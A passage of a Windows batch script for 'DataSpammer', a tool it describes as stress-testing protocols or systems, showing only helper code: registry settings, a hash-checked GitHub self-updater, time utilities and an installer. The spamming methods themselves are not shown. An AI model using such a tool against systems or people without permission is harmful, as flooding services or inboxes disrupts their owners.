    :: Automated Change (no user interaction):
    ::   call :update_config "logging" "" "1"
    ::
    :: Parameters:
    ::   %1 - Registry key name (e.g. logging, default-filename)
    ::   %2 - Prompt text for user input (leave empty for automated mode)
    ::   %3 - New value (leave empty to request user input)
    ::
    :: Behavior:
    ::   - Writes the value to HKCU\Software\DataSpammer
    ::   - Logs the change if logging is enabled
    ::   - Performs basic error handling for registry operations
    :: ==========================================================
    if "%~1"=="" (
        %errormsg%
        call :color _Red "[Error][:update_config] Registry key name is missing." error
        exit /b 1
    )

    set "key=%~1"
    set "prompt=%~2"
    set "new_value=%~3"

    if "%new_value%"=="" (
        set /p "new_value=!prompt! "
    )

    reg add "HKCU\Software\DataSpammer" /v "%key%" /t REG_SZ /d "%new_value%" /f >nul
    call :log Changed_%key%:%new_value% WARN

    :: Check if the registry command was successful
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Error updating registry key %key%." error
        exit /b 1
    ) else (
        call :color _Green "Successfully updated %key% to '%new_value%.'" okay
    )
    call :reg_hash_check_clear
    exit /b 0

:done
    :: Display Done Window
    call :check_args :done "%~1"
    if "%errorlevel%"=="1" (
        %errormsg%
    )
    %cls.debug%
    if "%done_flag%"=="exit" (
        goto cancel
    ) else if "%done_flag%"=="silent" (
        goto menu
    ) else if "%done_flag%"=="call" (
        exit /b 0
    )

    echo:
    %$Echo% "   ____        _        ____                                           
    %$Echo% "  |  _ \  __ _| |_ __ _/ ___| _ __   __ _ _ __ ___  _ __ ___   ___ _ __
    %$Echo% "  | | | |/ _` | __/ _` \___ \| '_ \ / _` | '_ ` _ \| '_ ` _ \ / _ \ '__|
    %$Echo% "  | |_| | (_| | || (_| |___) | |_) | (_| | | | | | | | | | | |  __/ |  
    %$Echo% "  |____/ \__,_|\__\__,_|____/| .__/ \__,_|_| |_| |_|_| |_| |_|\___|_|  
    %$Echo% "                             |_|                                                                    


    
    call :sys_lt 1
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Green "%~1" okay
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Blue "Do you want to Close the Script or Go to the Menu?" info
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Green "[1] Menu"  
    echo:
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[2] Close"
    echo:
    call :sys_lt 1
    choice /C 12 /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==2 goto cancel
        if %_erl%==1 goto menu
    goto done


:scoop_test
    for /f "delims=" %%a in ('where scoop 2^>nul') do (
        set "where_output=%%a"
    )  

    if not defined where_output (
        echo Scoop is not installed!
        exit /b 1
    )

    scoop search dataspammer
    exit /b 0

:help_startup
    cls
    :: Display Help Message
    echo:
    echo:
    echo Dataspammer: 
    echo    Script to stress-test various Protocols or Systems
    echo    For educational purposes only.
    echo:
    echo Usage dataspammer [Argument] 
    echo       %script_name%.%ending% [Argument]
    echo:
    echo Parameters: 
    echo    help    Show this Help Dialog
    echo:
    echo    update  Check for Updates and exit afterwards
    echo:
    echo    faststart   Start the Script without checking for Anything 
    echo:
    echo    remove  Remove the Script and its components from your System
    echo:
    echo    start   Directly start a Spam Method
    echo:
    echo    noelev  Start the Script without Administrator
    echo:
    echo    debug   Generate Debug Log (Requires Admin / UAC)
    echo:
    echo    monitor     Opens the Monitor Socket
    echo:
    echo    update.script     Force Update the Script
    echo:
    echo    version     Show Version
    echo:
    echo    install       Start the Installer
    echo:
    echo    /b      Exit while keeping CMD Window (can be combined with other Arguments)
    echo:
    echo    /v      Show Verbose Output (can be combined with other Arguments)
    echo:
    echo:
    exit /b %errorlevel%


:update_script
    reg query "HKCU\Software\DataSpammer" /v scoopinstall >%destination21% && call :color _Green "Detected Scoop installed Script." okay & start wt cmd.exe /c "scoop update dataspammer%LANG%"
    %cls.debug%
    :: Updated in v6
    :: Old one used seperate file / wget & curl & iwr
    call :log Creating_Update_Script INFO
    
    set "latest_release_tag="
    set "api_tmp=%temp%\ds_apianswer.txt"
    curl -s %api_url% > "%api_tmp%"
    if exist "%api_tmp%" (
        for /f "tokens=2 delims=:, " %%a in ('findstr /R /C:"\"tag_name\"" "%api_tmp%"') do (
            set "latest_release_tag=%%a"
        )
        del "%api_tmp%" >nul 2>&1
    )
    if not defined latest_release_tag (
        %errormsg%
        call :color _Red "Failed to fetch latest release tag from GitHub." error
        pause
        exit /b 1
    )
    set "latest_release_tag=%latest_release_tag:"=%"
    set "update_url=https://github.com/PIRANY1/DataSpammer/releases/download/%latest_release_tag%/"

    cd /d "%~dp0"
    set "TMP_DIR=%temp%\dts.update"
    rd /s /q "%TMP_DIR%" 2>nul
    call :ensure_writable "%TMP_DIR%" dir TMP_DIR "%LOCALAPPDATA%\DataSpammer\UpdateTmp"


    :: Download Files via BITS
    for %%F in (dataspammer.%ending% README.md LICENSE) do (
        bitsadmin /transfer upd "%update_url%%%F" "%TMP_DIR%\%%F"
        if errorlevel 1 (
            %errormsg%
            call :color _Red "Download failed for %%F." error
            pause
            exit /b 1
        )
    )

    :: Download Hashes
    for %%F in (dataspammer.%ending% README.md LICENSE) do (
        bitsadmin /transfer upd "%update_url%%%F.hash" "%TMP_DIR%\%%F.hash"
        if errorlevel 1 (
            %errormsg%
            call :color _Red "Download failed for %%F.hash." error
            pause
            exit /b 1
        )
    )

    setlocal EnableDelayedExpansion
    set "files=dataspammer.%ending% readme.md license"
    set "failcount=0"

    for %%F in (%files%) do (
        :: Calculate Hash of Local Files
        certutil -hashfile "%TMP_DIR%\%%F" SHA256 > "%TMP_DIR%\%%F.calc"

        :: Parse Hash from .calc File
        for /f "delims=" %%A in ('%powershell_short% -Command "(Get-Content '%TMP_DIR%\%%F.calc' | Select-String -Pattern '([0-9a-fA-F]{64})').Matches.Groups[1].Value"') do (
            set "sha256_actual=%%A"
        )

        :: Pull Hash from Remote File
        for /f "delims=" %%A in ('%powershell_short% -Command "(Get-Content '%TMP_DIR%\%%F.hash' | Select-String -Pattern '([0-9a-fA-F]{64})').Matches.Groups[1].Value"') do (
            set "sha256_expected=%%A"
        )

        :: Compare
        if /i "!sha256_actual!" neq "!sha256_expected!" (
            %errormsg%
            call :color _Red "Hash mismatch at %%F:" error
            call :color _Red "    Expected: !sha256_expected!" error
            call :color _Red "    Found   : !sha256_actual!" error
            call :color _Red "Download Failed." error
            pause
            set /a failcount+=1
        ) else (
            call :color _Green "%%F OK!" okay
        )
    )

    if !failcount! gtr 0 (
        %errormsg%
        call :color _Red "Hash Check failed for !failcount! files." error
        call :color _Red "Exiting Updater." error
        pause
        endlocal
        goto cancel
    ) else (
        call :color _Green "All files passed the Hash Check." okay
    )

    :: Check for Certutil, Required for Encryption
    set "where_output="
    for /f "delims=" %%a in ('where certutil 2^>nul') do (
        set "where_output=%%a"
    )  

    if not defined where_output goto move_new_files
    :: Encrypt new Files, when current Version is already encrypted
    reg query "HKCU\Software\DataSpammer" /v Token >%destination21% || goto move_new_files

    call :color _Green "Encrypting newly downloaded Files..." okay
    echo FF FE 0D 0A 63 6C 73 0D 0A >  "%TMP_DIR%\temp_hex.txt"
    certutil -f -decodehex "%TMP_DIR%\temp_hex.txt" "%TMP_DIR%\temp_prefix.bin"
    %move_short% "%TMP_DIR%\dataspammer.bat" "%TMP_DIR%\original_dataspammer.bat"
    copy /b "%TMP_DIR%\temp_prefix.bin" + "%TMP_DIR%\original_dataspammer.bat" "%TMP_DIR%\dataspammer.bat"
    %erase_short% "%TMP_DIR%\original_dataspammer.bat"
    %erase_short% "%TMP_DIR%\temp_hex.txt"
    %erase_short% "%TMP_DIR%\temp_prefix.bin"
    Cipher /E "%TMP_DIR%\dataspammer.bat"

    :move_new_files
    call :ensure_writable "%~dp0" dir
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Target directory %~dp0 is not writable. Update aborted safely." error
        pause
        endlocal
        goto cancel
    )
    if "%is_compiled%"=="1" if exist "%~dp0dataspammer.exe" (
        attrib -r -s -h "%~dp0dataspammer.exe" >nul 2>&1
        move /Y "%~dp0dataspammer.exe" "%~dp0dataspammer.exe.old" >nul 2>&1
    )
    if exist "%~dp0README.md" attrib -r -s -h "%~dp0README.md" >nul 2>&1
    if exist "%~dp0LICENSE" attrib -r -s -h "%~dp0LICENSE" >nul 2>&1
    %move_short% /Y "%TMP_DIR%\dataspammer.%ending%" "%~dp0dataspammer.%ending%"
    %move_short% /Y "%TMP_DIR%\README.md" "%~dp0README.md"
    %move_short% /Y "%TMP_DIR%\LICENSE" "%~dp0LICENSE"
    rd /s /q "%TMP_DIR%" 2>nul
    endlocal
    start %elevPath% cmd.exe /c "%~f0" update-install
    goto cancel


:version
    curl -s %api_url% > "%temp%\apianswer.txt"
    for /f "tokens=2 delims=:, " %%a in ('findstr /R /C:"\"tag_name\"" "%temp%\apianswer.txt"') do (
        set "latest_version=%%a"
    )
    set "latest_version=%latest_version:"=%"
    del "%temp%\apianswer.txt"
    echo DataSpammer Script
    echo Current Version: %current_script_version% (%edition%)
    echo Newest Stable Release: %latest_version%
    echo: 
    exit /b %errorlevel%

:generate_random
    :: ==========================================================
    :: Random String Generator
    :: ----------------------------------------------------------
    :: Generates a random string based on the specified type
    :: and length.
    ::
    :: Parameters:
    ::   %1 - Character set type:
    ::        numbers  = 0-9
    ::        letters  = A-Z, a-z
    ::        all      = numbers, letters and special characters
    ::
    ::   %2 - Length of the string (number of characters)
    ::
    :: Example:
    ::   call :generate_random all 40
    ::
    :: Example Output:
    ::   Random string: fjELw0oV2nA.nDgx4Jk1vNal,2sMS8tSYhDYAP9-
    :: ==========================================================
    call :check_args :generate_random "%~1" "%~2"
    if "%errorlevel%"=="1" (
        set "random_gen=ERROR"
        exit /b 1
    )    
    setlocal EnableDelayedExpansion
    set "type=%~1"
    set "length=%~2"
    
    :: Define allowed characters based on type
    if /I "%type%"=="numbers" (
        set "chars=0123456789"
    ) else if /I "%type%"=="letters" (
        set "chars=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
    ) else if /I "%type%"=="all" (
        set "chars=0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz:,.-;!?"
    ) else (
        %errormsg%
        call :color _Red "Unknown type: %type%"
        call :log Unknown_Type_%type% ERROR
        call :log Caught_At_:generate_random ERROR
        exit /b 1
    )
    
    :: Escape quotes properly in PowerShell call
    set "pscmd=powershell -NoProfile -Command \""
    set "pscmd=!pscmd!$chars='!chars!'; "
    set "pscmd=!pscmd!$len=%length%; "
    set "pscmd=!pscmd!(-join (1..$len | ForEach-Object { $chars[(Get-Random -Minimum 0 -Maximum $chars.Length)] }))"
    set "pscmd=!pscmd!\""
    
    for /f "usebackq delims=" %%a in (`!pscmd!`) do (
        set "random_gen=%%a"
    )
    endlocal & set "random_gen=%random_gen%"
    exit /b 0

:check_args
    :: %1 = Origin (for logging)
    :: %2+ = Arguments to check
    :: Example: call :check_args :generate_random %1 %2 ...
    
    set "i=2"
    
    :check_loop
    call set "arg=%%~%i%%"
    if "!arg!"=="" (
        %errormsg%
        call :color _Red "[Error][%~1] Argument #%i% is missing. Please report this Issue on GitHub." error
        call :color _Yellow "Waiting 2 Seconds..."
        call :sys_lt 4 
        call :log Caught_Error: ERROR
        call :log At_:check_args ERROR
        call :log From:_%~1_#%i%_is_missing ERROR
        exit /b 1
    )
    
    set /a i+=1
    call set "next=%%~%i%%"
    if defined next (
        goto :check_loop
    )
    exit /b 0
    
:: -------------------------------------------------------------------
:: Function Usage Example: TimeDifference
::
:: Description:
::   Calculates the absolute time difference between two given timestamps
::   in the format HH:MM:SS,CC (%time% format).
::
:: Arguments:
::   %1 - Start time (e.g. "21:32:22,32")
::   %2 - End time   (e.g. "21:50:22,32")
::
:: Example call:
::   call :TimeDifference "21:32:22,32" "21:50:22,32" > tmp_time.txt
::
:: Output:
::   The result (duration in MM:SS:CC format) will be written to the file "tmp_time.txt".
::   It can be loaded into a variable like this:
::       set /p diff.full=<tmp_time.txt
::       del tmp_time.txt
::
:: Example Output:
::   Diff : 18:00:00
::
:: Note:
::   This function uses only standard batch features and works even
::   when times cross over a minute/hour, but not midnight.
:: -------------------------------------------------------------------

:TimeDifference
    setlocal EnableDelayedExpansion
    call :check_args :TimeDifference "%~1" "%~2"
    if "%errorlevel%"=="1" (
        %errormsg%
        exit /b 1
    )

    :: Parse time1
    set "time1=%~1"
    set "H1=%time1:~0,2%"
    set "M1=%time1:~3,2%"
    set "S1=%time1:~6,2%"
    set "C1=%time1:~9,2%"

    :: Parse time2
    set "time2=%~2"
    set "H2=%time2:~0,2%"
    set "M2=%time2:~3,2%"
    set "S2=%time2:~6,2%"
    set "C2=%time2:~9,2%"

    :: Convert to centiseconds
    set /a total1 = (1%H1% %% 100)*360000 + (1%M1% %% 100)*6000 + (1%S1% %% 100)*100 + (1%C1% %% 100)
    set /a total2 = (1%H2% %% 100)*360000 + (1%M2% %% 100)*6000 + (1%S2% %% 100)*100 + (1%C2% %% 100)

    :: Difference
    if !total2! GEQ !total1! (
        set /a diff = total2 - total1
    ) else (
        set /a diff = total1 - total2
    )

    :: Breakdown
    set /a diffMin = diff / 6000
    set /a remainder = diff %% 6000
    set /a diffSec = remainder / 100
    set /a diffCent = remainder %% 100

    :: Format 2-digit
    if !diffMin! LSS 10 set "diffMin=0!diffMin!"
    if !diffSec! LSS 10 set "diffSec=0!diffSec!"
    if !diffCent! LSS 10 set "diffCent=0!diffCent!"

    :: Output
    echo !diffMin!:!diffSec!:!diffCent!
    exit /b

:: -------------------------------------------------------------------
:: Calculates the difference in milliseconds between two time strings.
:: Input needs to be in the specified Format (or from %time%)
:: Arguments:
::   %1 - Start time (e.g. "21:32:22,32")
::   %2 - End time   (e.g. "21:50:22,32")
:: Output:
::   Sets the variable 'timeDiffMs' to the difference in milliseconds.
::
:: Example: 
:: call :TimeDiffInMs "21:32:22,32" "21:50:22,32"
:: echo Time difference: %timeDiffMs% ms
:: exit /b 0
:: -------------------------------------------------------------------
:TimeDiffInMs
    setlocal
    set "start=%~1"
    set "end=%~2"

    set "start=%start: =0%"
    set "end=%end: =0%"

    for /f "tokens=1-4 delims=:,. " %%a in ("%start%") do (
        set /a "h1=100%%a %% 100", "m1=100%%b %% 100", "s1=100%%c %% 100", "c1=100%%d %% 100"
    )
    for /f "tokens=1-4 delims=:,. " %%a in ("%end%") do (
        set /a "h2=100%%a %% 100", "m2=100%%b %% 100", "s2=100%%c %% 100", "c2=100%%d %% 100"
    )

    set /a "total1=((h1*3600) + (m1*60) + s1) * 100 + c1"
    set /a "total2=((h2*3600) + (m2*60) + s2) * 100 + c2"

    set /a "diff=total2 - total1"

    if %diff% lss 0 set /a "diff+=8640000"

    set /a "diffMs=diff * 10"

    endlocal & set "timeDiffMs=%diffMs%"
    exit /b


:: -------------------------------------------------------------------
:: Clears the Values of the specified variables (passed as arguments)
:: -------------------------------------------------------------------
:clean_variables
    for %%V in (%*) do set "%%V="
    exit /b 0


:: -------------------------------------------------------------------
:: Normalizes a time string to the format HH:MM:SS,MMM
:: Accepts both DE (comma) and EN (dot) decimal separators
:: Input:
::   %1 - Time string (e.g. "21:32:22,32" or "21:32:22.32" or from %time%)
:: Output:
::   Sets the output variable (%2) to a normalized time string
::   Always uses comma as separator and 3-digit milliseconds, e.g. "21:32:22,032"
::
:: Example:
:: call :NormalizeTime "21:32:22,32" normalized
:: echo Normalized time: %normalized%
:: call :NormalizeTime "21:32:22.5" normalized
:: echo Normalized time: %normalized%
:: -------------------------------------------------------------------

:NormalizeTime
    setlocal
    set "t=%~1"

    set "t=%t:.=,%"

    for /f "tokens=1-4 delims=:," %%a in ("%t%") do (
        set "H=%%a"
        set "M=%%b"
        set "S=%%c"
        set "MS=%%d"
    )

    if not defined MS set "MS=000"

    if "%MS%"=="" set "MS=000"
    if "%MS:~1%"=="" set "MS=%MS%00"
    if "%MS:~2%"=="" set "MS=%MS%0"

    endlocal & set "%~2=%H%:%M%:%S%,%MS%"
    exit /b

:standby
    :: Display Standby Screen & Exit after 10 minutes
    %cls.debug%
    call :color _White "=================================================="
    %$Echo% "    ____  _                  _ _
    %$Echo% "   / ___|| |_ __ _ _ __   __| | |__  _   _
    %$Echo% "   \___ \| __/ _` | '_ \ / _` | '_ \| | | |
    %$Echo% "    ___) | || (_| | | | | (_| | |_) | |_| |
    %$Echo% "   |____/ \__\__,_|_| |_|\__,_|_.__/ \__, |
    %$Echo% "                                     |___/
    call :color _White "--------------------------------------------------"
    call :color _Yellow "The script has entered standby after 2 minutes of inactivity."
    call :color _Green "Press any key to continue..."
    call :color _Blue "(The script will auto-exit in 10 minutes if no key is pressed)"
    call :color _White "=================================================="

    call :log Entered_Standby INFO
    "%timeout%" /t 600 >nul
    if errorlevel 1 (
        call :color _Green "Timeout reached. Exiting..."
        call :log Exiting_Script_Due_To_Inactivity INFO
        goto cancel
    )
    call :log Exited_Standby INFO
    call :color _Green "Resuming..." 
    exit /b 0


:: -------------------------------------------------------------------
:: hash_gen Batch function (callable)
:: Purpose:
::   Compute a SHA-256 hash using PowerShell and store the resulting
::   lowercase hex digest in a batch variable whose name is supplied.
::
:: Usage:
::   call :hash_gen resultVar input
::     resultVar - name of the batch variable to set (do NOT include %)
::     input     - path to file (quote if contains spaces)
::
:: Output:
::   Sets %resultVar% to the SHA-256 hex digest (lowercase). On error,
::   the variable is set to an empty string.
::
:: Notes:
::   - Uses PowerShell's Get-FileHash for files and .NET SHA256 for strings.
::   - Encoding for string hashing is UTF-8.
::   - This is a label you can include inside any .bat/.cmd and call via CALL.
:: -------------------------------------------------------------------

:hash_gen
    set "resultVar=%~1"
    set "hash="

    for /f "usebackq delims=" %%H in (`%powershell_short% -NoProfile -Command "Get-FileHash -LiteralPath '%~3' -Algorithm SHA256 | Select-Object -ExpandProperty Hash"`) do (
        set "hash=%%H"
    )

    set "%resultVar%=%hash%"
    exit /b 0


:reg_hash_check
    :: No Logging here, because the settings arent loaded yet (we are verifing the integrity of the settings)
    if defined unsecure (
        call :color _Red "Unsecure Mode Enabled, Skipping Registry Check" warning
        call :sys_lt 2
        exit /b 0
    )

    set "data="
    for /f "delims=" %%a in ('reg query "HKCU\Software\DataSpammer"') do (
        set "data=!data!%%a"
    )

    set "data=!data: =!"
    echo Raw Registry Data: !data! >%destination%
    
    set "reg_tmp_dir=%temp%"
    call :ensure_writable "%reg_tmp_dir%" dir reg_tmp_dir "%LOCALAPPDATA%\DataSpammer\Temp"
    echo(!data!> "%reg_tmp_dir%\hash_input.tmp"
    call :hash_gen reg_hash file "%reg_tmp_dir%\hash_input.tmp"
    %erase_short% "%reg_tmp_dir%\hash_input.tmp" >%destination21%
    set "reg_hash=%reg_hash: =%"

    set "integrity_dir=%~dp0"
    if exist "%~dp0.integrity" (
        set "integrity_file=%~dp0.integrity"
    ) else if exist "%LOCALAPPDATA%\DataSpammer\.integrity" (
        set "integrity_file=%LOCALAPPDATA%\DataSpammer\.integrity"
    ) else (
        call :ensure_writable "%integrity_dir%" dir integrity_dir "%LOCALAPPDATA%\DataSpammer"
        if not "!integrity_dir:~-1!"=="\" set "integrity_dir=!integrity_dir!\"
        set "integrity_file=!integrity_dir!.integrity"
    )

    if exist "%integrity_file%" (
        for /f "usebackq delims=" %%A in ("%integrity_file%") do (
            set "stored_hash=%%A"
        )
    ) else (
        set "stored_hash=!reg_hash!"
        echo No stored hash found. Creating new integrity file. >%destination%
        call :ensure_writable "%integrity_file%" file integrity_file "%LOCALAPPDATA%\DataSpammer"
        attrib -h -s -r "%integrity_file%" >nul 2>&1
        echo !stored_hash! > "%integrity_file%"
        attrib +h +s "%integrity_file%" >nul 2>&1
    )

    call :log "Stored Hash:_!stored_hash!" INFO
    call :log "Current Hash:_!reg_hash!" INFO
    set "stored_hash=%stored_hash: =%"
    
    if /i "!reg_hash!"=="!stored_hash!" (
        call :color _Green "Registry Integrity Check Passed." okay
    ) else (
        %errormsg%
        call :color _Red "Registry Integrity Check Failed!" error
        call :color _Red "The Registry Settings have been altered since the last run." error
        call :color _Red "The Script may not function correctly." error
        pause
    )
    exit /b 0

:reg_hash_check_clear
    for %%I in ("%~dp0.integrity" "%LOCALAPPDATA%\DataSpammer\.integrity") do (
        if exist "%%~I" (
            attrib -h -s -r "%%~I" >%destination21%
            erase "%%~I" >%destination21%
            if exist "%%~I" (
                call :ensure_writable "%%~I" file
                attrib -h -s -r "%%~I" >%destination21%
                erase "%%~I" >%destination21%
            )
            call :color _White "Waiting for Changes to Propagate..." waiting
            call :sys_lt 2
            if exist "%%~I" (
                %errormsg%
                call :color _Red "Failed to Remove Integrity File. Please run: erase ""%%~I"" manually in the Terminal." error
                pause
                goto cancel
            ) else (
                call :color _Green "Cleared Integrity File." okay >%destination%
                call :color _Green "Location of Integrity File: %%~I" info >%destination%
            )
        )
    )
    exit /b 0

:win_version_check    
    :: Check for Windows Edition, OSType, Version and Build Number
    Set UseExpresssion=Reg Query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v "ProductName"
    for /F "tokens=*" %%X IN ('%UseExpresssion%') do Set OSEdition=%%X
    Set OSEdition=%OSEdition:*REG_SZ    =%
    If Defined ProgramFiles(x86) ( Set OSType=x64 ) Else ( Set OSType=x86 )
    Set UseExpresssion=Reg Query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v "ReleaseId"
    for /F "tokens=*" %%X IN ('%UseExpresssion%') do Set OSVersion=%%X
    Set OSVersion=%OSVersion:*REG_SZ    =%
    If %OSVersion% LSS 2009 GoTo BuildNo
    Set UseExpresssion=Reg Query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v "DisplayVersion"
    for /F "tokens=*" %%X IN ('%UseExpresssion%') do Set OSVersion=%%X
    Set OSVersion=%OSVersion:*REG_SZ    =%
    :BuildNo
    Set UseExpresssion=Ver
    for /F "tokens=*" %%X IN ('%UseExpresssion%') do Set OSBuild=%%X
    Set OSBuild=%OSBuild:*10.0.=%
    Set OSBuild=%OSBuild:~0,-1%
    
    :: %OSEdition%
    :: Type: %OSType%
    :: Version: %OSVersion%
    :: Build: %OSBuild%
    exit /b 0


:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: -------------------------------------------------DataSpammer.bat  <- Transition -> Install.bat----------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------


:installer_main_window    
    if exist "%~dp0\install.bat" ( call :v6_port )

    set "installer_is_admin=1"
    if "%noelev%"=="1" (
        set "installer_is_admin=0"
    ) else (
        net session >%destination21%
        if !errorLevel! neq 0 (
            call :color _Yellow "Administrator Privileges are recommended for the Installer. Requesting UAC..." warning
            call :sys_lt 2
            %powershell_short% -Command "Start-Process '%~f0' -ArgumentList 'install' -Verb runAs" >nul 2>&1
            if not errorlevel 1 goto cancel
            set "installer_is_admin=0"
            call :color _Yellow "UAC was cancelled or unavailable. Continuing in User-Mode (LocalAppData)." warning
            call :sys_lt 2
        )
    )
    if "%verbose%"=="1" (
        call :color _Green "Verbose Output is Enabled" warning
        set "destination=CON"
        set "destination21=CON"
        set "cls.debug=echo: "
    )


    call :hash_check
    @title DataSpammer - Install
    %$Echo% "   ____        _        ____
    %$Echo% "  |  _ \  __ _| |_ __ _/ ___| _ __   __ _ _ __ ___  _ __ ___   ___ _ __
    %$Echo% "  | | | |/ _` | __/ _` \___ \| '_ \ / _` | '_ ` _ \| '_ ` _ \ / _ \ '__|
    %$Echo% "  | |_| | (_| | || (_| |___) | |_) | (_| | | | | | | | | | | |  __/ |
    %$Echo% "  |____/ \__,_|\__\__,_|____/| .__/ \__,_|_| |_| |_|_| |_| |_|\___|_|
    %$Echo% "                             |_|


    call :color _Red "Made by PIRANY - %current_script_version% - Batch"
    echo:
    call :sys_lt 1
    call :color _White "This Installer will lead you through the process of installing the DataSpammer Utility."
    call :sys_lt 1
    echo:
    call :sys_lt 1
    if "%installer_is_admin%"=="1" (
        call :color _Green "[1] Use Program Files as Installation Directory"
    ) else (
        call :color _Green "[1] Use LocalAppData (%LOCALAPPDATA%) as Installation Directory (Recommended without Admin)"
    )
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Blue "[2] Use Custom Directory"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Yellow "[3] Portable Install (only add required Registry Keys)"
    echo: 
    call :sys_lt 1
    echo:
    echo:
    call :sys_lt 1
    choice /C 123S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            if "%installer_is_admin%"=="1" (
                set "directory=%ProgramFiles%"
            ) else (
                set "directory=%LOCALAPPDATA%"
            )
        )
        if %_erl%==2 set /p directory=Enter the Directory:
        if %_erl%==3 goto portable_install
        if %_erl%==4 call :standby
    if not defined directory ( goto installer_main_window )

    :: Add Backslash if not present
    if not "%directory:~-1%"=="\" set "directory=%directory%\"

    :: Check & auto-repair permissions for chosen base directory (fallback to LocalAppData if blocked)
    call :ensure_writable "%directory%" dir directory "%LOCALAPPDATA%"
    if errorlevel 1 (
        call :color _Red "Please choose a different directory." error
        call :sys_lt 6
        goto installer_main_window
    )
    if not "%directory:~-1%"=="\" set "directory=%directory%\"
    set "startmenushortcut_menu=call :color _Red ""[1] (Not Included) Startmenu Shortcut"""
    set "desktopicon_menu=call :color _Red ""[2] (Not Included) Desktop Shortcut"""
    set "addpath_menu=call :color _Red ""[3] (Not Included) Add to Path"""


:installer_menu_select    
    call :sys_lt 1
    call :color _Blue "The script will install itself in the following directory: ""%directory%"""
    call :sys_lt 1
    echo:
    call :sys_lt 1
    %startmenushortcut_menu%
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    %desktopicon_menu%
    call :sys_lt 1
    echo: 
    call :sys_lt 1
    %addpath_menu%
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Green "[4] Done/Skip"
    call :sys_lt 1
    echo:
    call :sys_lt 1
    call :color _Red "[5] De-select All Options"
    echo:
    echo:
    choice /C 12345S /T 120 /D S  /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 (
            %cls.debug%
            set "startmenushortcut_menu=call :color _Green ""[1] (Included) Startmenu Shortcut"""
            set "startmenushortcut=1" 
            goto installer_menu_select
        )
        if %_erl%==2 (
            %cls.debug%
            set "desktopicon_menu=call :color _Green ""[2] (Included) Desktop Shortcut"""
            set "desktopicon=1"
            goto installer_menu_select
        )
        if %_erl%==3 (
            %cls.debug%
            set "addpath_menu=call :color _Green ""[3] (Included) Add to Path"""
            set "addpath=1"
            goto installer_menu_select
        )
        if %_erl%==4 goto installer_start_copy
        if %_erl%==5 (
            set "startmenushortcut_menu=call :color _Red ""[1] (Not Included) Startmenu Shortcut"""
            set "desktopicon_menu=call :color _Red ""[2] (Not Included) Desktop Shortcut"""
            set "addpath_menu=call :color _Red ""[3] (Not Included) Add to Path"""
            goto installer_menu_select
        )
        if %_erl%==6 call :standby
    goto installer_menu_select


:installer_start_copy    
    :: Resync Time to avoid issues with BITS
    w32tm /resync >%destination21%
    
    set "directoryfull=%directory%DataSpammer\"
    call :ensure_writable "%directoryfull%" dir directoryfull "%LOCALAPPDATA%\DataSpammer"
    if errorlevel 1 (
        %errormsg%
        call :color _Red "Could not create or repair permissions for installation directory." error
        pause
        goto installer_main_window
    )
    if not "%directoryfull:~-1%"=="\" set "directoryfull=%directoryfull%\"

    cd /d "%~dp0"
    if /I not "%~dp0"=="%directoryfull%" (
        if exist "%directoryfull%dataspammer%~x0" (
            call :ensure_writable "%directoryfull%dataspammer%~x0" file
            attrib -r -s -h "%directoryfull%dataspammer%~x0" >nul 2>&1
        )
        copy /Y "%~dp0dataspammer%~x0" "%directoryfull%dataspammer%~x0" >%destination21%
        if errorlevel 1 (
            call :ensure_writable "%directoryfull%" dir
            copy /Y "%~dp0dataspammer%~x0" "%directoryfull%dataspammer%~x0" >%destination21%
        )
        if not exist "%directoryfull%dataspammer%~x0" (
            %errormsg%
            call :color _Red "Failed to copy dataspammer%~x0 to %directoryfull%. Installation aborted safely." error
            pause
            goto installer_main_window
        )
        if exist "%~dp0README.md" %move_short% /Y "%~dp0README.md" "%directoryfull%README.md" >%destination21%
        if exist "%~dp0LICENSE" %move_short% /Y "%~dp0LICENSE" "%directoryfull%LICENSE" >%destination21%
    )


    set "update_url=https://github.com/PIRANY1/DataSpammer/releases/download/%current_script_version%/"
    if not exist "%directoryfull%README.md" ( 
        call :color _Green "Downloading README.md..." okay
        bitsadmin /transfer upd "%update_url%README.md" "%directoryfull%README.md" >%destination%
        if errorlevel 1 (
            %errormsg%
            call :color _Red "README.md Download failed. This is not critical." warning
            call :sys_lt 5
        )   
    )

    if not exist "%directoryfull%LICENSE" (
        call :color _Green "Downloading LICENSE..." okay
        bitsadmin /transfer upd "%update_url%LICENSE" "%directoryfull%LICENSE" >%destination%
        if errorlevel 1 (
            %errormsg%
            call :color _Red "LICENSE Download failed. This is not critical." warning
            call :sys_lt 5
        )  
    )

    :: Add Script to Windows App List (HKLM if admin, HKCU fallback if non-admin)
    net session >nul 2>&1
    if !errorlevel!==0 (
        if defined ProgramFiles(x86) (
            set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
        ) else ( 
            set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
        )
    ) else (
